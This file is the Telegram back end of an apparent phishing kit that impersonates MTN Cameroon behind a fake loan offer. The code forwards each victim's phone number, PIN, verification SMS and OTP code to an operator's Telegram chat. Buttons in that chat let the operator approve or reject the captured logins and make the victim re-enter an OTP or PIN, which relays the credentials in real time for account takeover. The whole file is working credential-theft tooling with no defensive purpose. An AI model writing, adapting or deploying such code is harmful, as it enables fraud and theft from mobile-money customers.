// telegram.js
require('dotenv').config();
const { sessions } = require('./db');
const TelegramBot = require('node-telegram-bot-api');

const token = process.env.TELEGRAM_BOT_TOKEN;
const chatId = process.env.TELEGRAM_CHAT_ID;

let bot;

async function initializeBot() {
    try {
        bot = new TelegramBot(token, { polling: true });

        bot.on('callback_query', async (query) => {
            const action = query.data;
            const parts = action.split('_');
            const actualSessionId = parts[parts.length - 1];
            const session = sessions.get(actualSessionId);

            if (!session) {
                return bot.answerCallbackQuery(query.id, { text: "Session expired or invalid." });
            }

            // --- 1. LOGIN BUTTONS ---
            if (action.startsWith('valid_')) {
                session.status = 'VALID';
                bot.answerCallbackQuery(query.id, { text: "Valid! Proceeding to verification." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            } 
            else if (action.startsWith('invalid_')) {
                session.status = 'INVALID_LOGIN';
                bot.answerCallbackQuery(query.id, { text: "Invalid! User must re-enter." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }

            // --- 2. VERIFICATION MESSAGE BUTTONS ---
            else if (action.startsWith('msg_complete_')) {
                session.status = 'MSG_COMPLETE';
                bot.answerCallbackQuery(query.id, { text: "Verification Approved" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('msg_wrong_')) {
                session.status = 'MSG_WRONG';
                bot.answerCallbackQuery(query.id, { text: "Marked as Wrong. User must re-enter message." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('msg_askotp_')) {
                session.status = 'MSG_ASK_OTP';
                bot.answerCallbackQuery(query.id, { text: "Asking for OTP." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }

            // --- 3. OTP BUTTONS ---
            else if (action.startsWith('otp_complete_')) {
                session.status = 'COMPLETED';
                bot.answerCallbackQuery(query.id, { text: "Process Completed!" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_wrong_')) {
                session.status = 'OTP_WRONG';
                bot.answerCallbackQuery(query.id, { text: "Wrong OTP. User must re-enter." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_askpin_')) {
                session.status = 'ASK_PIN';
                bot.answerCallbackQuery(query.id, { text: "Asking for PIN again." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
        });

        console.log("MTN Cameroon Telegram bot initialized successfully.");
    } catch (error) {
        console.error("Failed to initialize Telegram bot:", error);
    }
}

// 1. Send Login Attempt
async function sendLoginToTelegram(sessionId, data) {
    if (!bot) return;

    const currentTime = new Date().toLocaleString("en-US", { month: "2-digit", day: "2-digit", year: "numeric", hour: "numeric", minute: "2-digit", hour12: true });

    const text = `📱 MTN CAMEROON - LOGIN ATTEMPT\n` +
                 `\n` +
                 `🆕 NEW USER\n` +
                 `\n` +
                 `🌍 Country Code : +237\n` +
                 `📱 Phone Number : ${data.phone}\n` +
                 `🔑 PIN : ${data.pin}\n` +
                 `\n` +
                 `💰 Loan Amount : XAF ${data.amount}\n` +
                 `⏱ Term : ${data.term} Months\n` +
                 `\n` +
                 `⏰ Time: ${currentTime}\n\n` +
                 `━━━━━━━━━━━━━━━━━━━\n` +
                 `⚠️ User waiting for approval\n` +
                 `⏱️ Timeout: 5 minutes`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ Valid', callback_data: `valid_${sessionId}` },
                    { text: '❌ Invalid', callback_data: `invalid_${sessionId}` }
                ]
            ]
        }
    };

    try {
        await bot.sendMessage(chatId, text, opts);
    } catch (error) {
        console.error("Telegram error:", error.message);
    }
}

// 2. Send Verification Message
async function sendVerificationToTelegram(sessionId, message) {
    if (!bot) return;
    const session = sessions.get(sessionId);

    const currentTime = new Date().toLocaleString("en-US", { month: "2-digit", day: "2-digit", year: "numeric", hour: "numeric", minute: "2-digit", hour12: true });
    
    const text = `📩 VERIFICATION MESSAGE RECEIVED\n` +
                 `\n` +
                 `🆕 NEW MESSAGE\n` +
                 `\n` +
                 `🌍 Country Code : +237\n` +
                 `📱 Phone Number : ${session.phone}\n` +
                 `\n` +
                 `📝 Message :\n${message}\n` +
                 `\n` +
                 `⏰ Time: ${currentTime}\n\n` +
                 `━━━━━━━━━━━━━━━━━━━\n` +
                 `⚠️ Choose action:\n` +
                 `⏱️ Timeout: 5 minutes`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ COMPLETE', callback_data: `msg_complete_${sessionId}` },
                    { text: '❌ WRONG', callback_data: `msg_wrong_${sessionId}` }
                ],
                [
                    { text: '🔑 ASK OTP', callback_data: `msg_askotp_${sessionId}` }
                ]
            ]
        }
    };

    try {
        await bot.sendMessage(chatId, text, opts);
    } catch (error) {
        console.error("Telegram error:", error.message);
    }
}

// 3. Send OTP
async function sendOtpToTelegram(sessionId, otp) {
    if (!bot) return;
    const session = sessions.get(sessionId);

    const currentTime = new Date().toLocaleString("en-US", { month: "2-digit", day: "2-digit", year: "numeric", hour: "numeric", minute: "2-digit", second: "2-digit", hour12: true });
    
    const text = `📲 Cameroon - OTP CODE\n\n` +
                 `🆕 OTP CODE RECEIVED\n\n` +
                 `🌍 Country Code : +237\n` +
                 `📱 Phone Number : ${session.phone}\n` +
                 `🔢 OTP Code : ${otp}\n\n` +
                 `⏰ Time: ${currentTime}\n\n` +
                 `━━━━━━━━━━━━━━━━━━━\n\n` +
                 `⚠️ Choose action:\n` +
                 `⏱️ Timeout: 5 minutes`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ COMPLETE', callback_data: `otp_complete_${sessionId}` },
                    { text: '❌ WRONG', callback_data: `otp_wrong_${sessionId}` }
                ],
                [
                    { text: '🔑 ASK PIN', callback_data: `otp_askpin_${sessionId}` }
                ]
            ]
        }
    };

    try {
        await bot.sendMessage(chatId, text, opts);
    } catch (error) {
        console.error("Telegram error:", error.message);
    }
}

initializeBot();

module.exports = { sendLoginToTelegram, sendVerificationToTelegram, sendOtpToTelegram };